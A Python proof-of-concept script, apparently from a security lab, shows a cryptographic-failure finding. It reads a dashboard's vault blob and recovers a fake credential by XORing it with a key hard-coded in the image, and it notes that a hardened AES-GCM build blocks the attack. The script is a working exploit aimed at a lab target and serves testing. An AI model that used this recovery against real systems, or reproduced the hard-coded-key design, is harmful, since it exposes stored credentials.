"""PoC A02 (F-02): Cryptographic failures - weak vault blob, key in the image.

The vault "encrypts" the credential with a block-wise XOR under a key that is
hard-coded in the dashboard image. Anyone who reads the blob can recover the
credential offline with that key. The hardened build uses AES-256-GCM with a
key that is not in the source, so this offline recovery fails.
"""

from __future__ import annotations

import _poc

# The key committed in lab/dashboard/app.py as STATIC_VAULT_KEY.
STATIC_KEY = b"deploydash-static-key!!"


def main() -> None:
    _poc.banner("A02: read the vault blob and recover it offline")
    status, body = _poc.call(
        "GET", f"{_poc.DASHBOARD}/api/vault", headers={"X-API-Key": _poc.LEAD_KEY}
    )
    if status != 200 or not isinstance(body, dict):
        _poc.blocked(f"vault not readable: HTTP {status}")
    raw = bytes.fromhex(body["blob"])
    print(f"cipher reported by server: {body.get('cipher')}")

    blocks = [raw[i : i + 8] for i in range(0, len(raw), 8)]
    print(f"distinct 8-byte blocks: {len(set(blocks))}/{len(blocks)} (equality leaks under ECB)")
    recovered = bytes(b ^ STATIC_KEY[i % 8] for i, b in enumerate(raw))
    print(f"offline decryption with the image key: {recovered.decode(errors='replace')!r}")

    if b"AKIA-FAKE" in recovered:
        _poc.succeed("credential recovered from the vault blob with the baked-in key")
    _poc.blocked("credential not recovered; the image key does not decrypt the blob")


if __name__ == "__main__":
    main()
